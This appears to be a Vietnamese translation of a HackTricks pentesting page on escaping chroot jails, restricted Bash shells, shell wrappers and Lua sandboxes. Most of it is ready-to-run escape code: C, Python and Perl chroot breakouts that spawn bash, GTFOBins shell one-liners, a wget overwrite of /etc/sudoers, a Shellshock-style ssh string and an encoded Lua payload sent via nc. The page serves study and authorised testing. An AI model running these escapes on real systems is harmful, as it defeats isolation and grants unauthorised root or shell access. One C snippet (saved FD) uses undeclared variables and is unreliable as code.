# <span class="translation-source-anchor" id="escaping-from-jails"></span>Thoát khỏi jail

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Tìm kiếm trong** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **nếu bạn có thể thực thi bất kỳ tệp nhị phân nào có thuộc tính "Shell"**

## <span class="translation-source-anchor" id="chroot-escapes"></span>Thoát khỏi chroot

Theo [Wikipedia](https://en.wikipedia.org/wiki/Chroot#Limitations): Cơ chế chroot **không nhằm mục đích bảo vệ** trước hành vi can thiệp có chủ ý của **người dùng** **có đặc quyền** (**root**). Trên hầu hết các hệ thống, các môi trường chroot không lồng nhau đúng cách, và các chương trình chạy trong chroot **có đủ đặc quyền có thể thực hiện chroot lần thứ hai để thoát ra**.\
Thông thường, để thoát ra, bạn cần có quyền root bên trong chroot.<sup>[[4]](#references)</sup>

> [!TIP]
> **Công cụ** [**chw00t**](https://github.com/earthquake/chw00t) được tạo ra để khai thác các tình huống sau và thoát khỏi `chroot`.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + thư mục hiện tại

> [!WARNING]
> Nếu bạn có quyền **root** bên trong chroot, bạn **có thể thoát ra** bằng cách tạo **một chroot khác**. Điều này là do (trên Linux) không thể có hai chroot cùng tồn tại, vì vậy nếu bạn tạo một thư mục rồi **tạo chroot mới** trong thư mục đó khi **bạn đang ở bên ngoài thư mục ấy**, thì bạn sẽ ở **bên ngoài chroot mới** và do đó ở trong hệ thống tệp.
>
> Điều này xảy ra vì thông thường chroot KHÔNG chuyển thư mục làm việc của bạn sang thư mục được chỉ định, nên bạn có thể tạo chroot nhưng vẫn ở bên ngoài nó.<sup>[[4]](#references)[[5]](#references)</sup>

Thông thường, bạn sẽ không tìm thấy tệp nhị phân `chroot` bên trong jail chroot, nhưng bạn **có thể biên dịch, tải lên và thực thi** một tệp nhị phân:

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + FD đã lưu

> [!WARNING]
> Trường hợp này tương tự như trường hợp trước, nhưng ở đây **kẻ tấn công lưu một bộ mô tả tệp trỏ đến thư mục hiện tại** , rồi **tạo chroot trong một thư mục mới**. Cuối cùng, vì có **quyền truy cập** vào **FD** đó ở **bên ngoài** chroot, họ truy cập nó và **thoát ra**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + Fork + UDS (Unix Domain Socket)

> [!WARNING]
> Có thể truyền FD qua Unix Domain Socket, vì vậy:
>
> - Tạo tiến trình con (fork)
> - Tạo UDS để tiến trình cha và con có thể giao tiếp
> - Chạy chroot trong tiến trình con ở một thư mục khác
> - Trong tiến trình cha, tạo một FD trỏ đến thư mục nằm ngoài chroot của tiến trình con mới
> - Chuyển FD đó cho tiến trình con qua UDS
> - Tiến trình con chuyển thư mục làm việc sang FD đó; vì nó nằm ngoài chroot nên tiến trình con sẽ thoát khỏi vùng giam giữ.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>Root + Gắn kết

> [!WARNING]
>
> - Gắn thiết bị root (/) vào một thư mục bên trong chroot
> - Chroot vào thư mục đó
>
> Điều này khả thi trên Linux.<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - Gắn procfs vào một thư mục bên trong chroot (nếu chưa được gắn)
> - Tìm một PID có mục root/cwd khác, chẳng hạn: /proc/1/root
> - Chroot vào mục đó.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="root--fork"></span>Root(?) + Tạo tiến trình con

> [!WARNING]
>
> - Tạo một tiến trình Fork (tiến trình con), chroot vào một thư mục khác nằm sâu hơn trong FS rồi chuyển thư mục làm việc sang đó
> - Từ tiến trình cha, di chuyển thư mục chứa tiến trình con đến một thư mục nằm trước chroot của tiến trình con
> - Tiến trình con này sẽ thấy mình ở bên ngoài chroot.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - Việc một tiến trình có thể gắn kết với `ptrace` hay không phụ thuộc vào thông tin xác thực, các capability và những mô-đun bảo mật được bật như Yama; do đó, chính sách hệ thống có thể hạn chế việc gỡ lỗi giữa các tiến trình cùng người dùng.<sup>[[8]](#references)</sup>
> - Nếu được phép gắn kết, bạn có thể dùng ptrace để can thiệp vào một tiến trình và thực thi shellcode bên trong tiến trình đó ([xem ví dụ này](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Các vùng giam giữ Bash

### <span class="translation-source-anchor" id="enumeration"></span>Liệt kê

Lấy thông tin về vùng giam giữ:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="modify-path"></span>Sửa PATH

Kiểm tra xem bạn có thể sửa biến môi trường PATH hay không.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="using-vim"></span>Sử dụng vim

Nếu có Vim, hãy đặt tùy chọn `shell` thành một shell mà bạn có thể thực thi rồi gọi `:shell`.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Trình phân trang và trình xem trợ giúp

Nhiều môi trường bị hạn chế vẫn có sẵn **trình phân trang** hoặc **trình xem trợ giúp** . Thường sẽ nhanh hơn nếu khai thác chúng thay vì cố khôi phục `PATH`.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

Nếu có `git`, tùy chọn `--paginate` sẽ gửi đầu ra đến `less` hoặc `$PAGER`, rất hữu ích khi có thể thoát khỏi trình phân trang.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Các lệnh một dòng GTFOBins thường dùng

Khi đã biết những tệp nhị phân nào có thể truy cập, trước tiên hãy thử các chương trình thường dùng để khởi chạy shell:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

Nếu bạn chỉ có thể **chèn đối số** vào một lệnh được phép (thay vì tự do chạy lệnh đó), hãy kiểm tra cả **GTFOArgs**.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="create-script"></span>Tạo tập lệnh

Kiểm tra xem bạn có thể tạo một tệp thực thi với nội dung là _/bin/bash_ hay không

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="get-bash-from-ssh"></span>Lấy bash qua SSH

Nếu truy cập qua ssh, bạn thường có thể yêu cầu máy chủ chạy một **chương trình khác** thay vì shell đăng nhập bị hạn chế.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

Nếu `ssh` là một trong số ít tệp nhị phân được phép chạy cục bộ, hãy nhớ rằng nó cũng có thể bị khai thác như một **GTFOBin**; các tùy chọn `LocalCommand` và `ProxyCommand` sẽ thực thi những lệnh trợ giúp được cấu hình cục bộ.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Khai báo

Trong Bash, nameref chuyển hướng phép gán sang một biến khác, còn việc thêm một phần tử vào `BASH_CMDS` sẽ thêm lệnh đó vào bảng băm lệnh nội bộ của Bash.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Tùy chọn `-O` của Wget ghi nội dung đã tải xuống vào tệp đầu ra được chỉ định; nếu có quyền ghi vào đường dẫn đó, bạn có thể ghi đè một tệp như `/etc/sudoers`.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Các trình bao bọc shell bị hạn chế (`git-shell`, `rssh`, `lshell`)

Một số môi trường không đưa bạn vào `rbash` thuần túy mà dùng các **trình bao bọc** như `git-shell`, `rssh` hoặc `lshell`:

- `git-shell` chỉ chấp nhận các lệnh Git phía máy chủ cùng những gì có trong `~/git-shell-commands/`. Nếu thư mục đó tồn tại, hãy chạy `help` để liệt kê các hành động tùy chỉnh được phép. Nếu bạn có thể **ghi** vào đó, mọi tệp thực thi được đặt trong thư mục này đều có thể truy cập được.<sup>[[3]](#references)</sup>
- `rssh` / `lshell` thường chỉ cho phép `scp`, `sftp`, `rsync` hoặc các thao tác kiểu Git. Trong những trường hợp đó, trước tiên hãy tập trung vào **các cách ghi tệp** : tải `authorized_keys`, một tệp khởi động shell hoặc một tập lệnh trợ giúp lên vị trí có thể ghi, rồi kết nối lại bằng `ssh -t ...`.
- Nếu trình bao bọc chỉ lọc dòng lệnh, hãy liệt kê các tệp nhị phân có thể truy cập rồi chuyển sang **GTFOBins / GTFOArgs**.

### <span class="translation-source-anchor" id="other-tricks"></span>Các thủ thuật khác

Cũng xem:

- [**Fireshell Security - Kỹ thuật thoát khỏi shell Linux bị hạn chế**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - Thoát khỏi shell Linux bị hạn chế**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**Trang này cũng có thể hữu ích:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Môi trường cô lập Python

Các mẹo thoát khỏi Python jail trong trang sau:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Môi trường cô lập Lua

Trong trang này, bạn có thể tìm thấy các hàm toàn cục mà bạn có thể truy cập bên trong Lua: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

Các hàm tiêu chuẩn `load`, `string.char` và `os.execute` có thể tạo và chạy đoạn mã này khi chúng khả dụng.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

Bạn cũng có thể lấy một hàm trong bảng bằng `rawget` thay vì cú pháp dấu chấm.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Dùng `pairs` để liệt kê các mục trong một bảng thư viện.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

Thứ tự mà `pairs` dùng để liệt kê các chỉ mục của bảng không được xác định, vì vậy đừng dựa vào việc một hàm cụ thể xuất hiện đầu tiên. Nếu cần thực thi một hàm cụ thể, bạn có thể dùng tấn công vét cạn bằng cách tải các môi trường Lua khác nhau và gọi hàm đầu tiên của thư viện.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Mở shell Lua tương tác**: Nếu đang ở trong một shell Lua bị giới hạn, bạn có thể mở một shell Lua mới (và hy vọng là không bị giới hạn) bằng cách gọi `debug.debug()`, thao tác này sẽ vào chế độ tương tác.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Chw00t: Cách thoát khỏi nhiều giải pháp chroot khác nhau (Bucsay Balazs, bài nói chuyện và slide tại DeepSec)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [Sổ tay tham khảo GNU Bash – Shell bị hạn chế](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – công cụ thoát chroot](https://github.com/earthquake/chw00t)
- [6] [unix(7) – trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – tài liệu Vim](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Các lệnh dựng sẵn của Bash – Sổ tay tham khảo GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Các biến Bash – Sổ tay tham khảo GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [Sổ tay GNU Wget](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – trang hướng dẫn sử dụng OpenBSD](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – trang hướng dẫn sử dụng OpenBSD](https://man.openbsd.org/ssh_config)
- [16] [Sổ tay tham khảo Lua 5.4](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: Danh sách vectơ khai thác chèn đối số](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
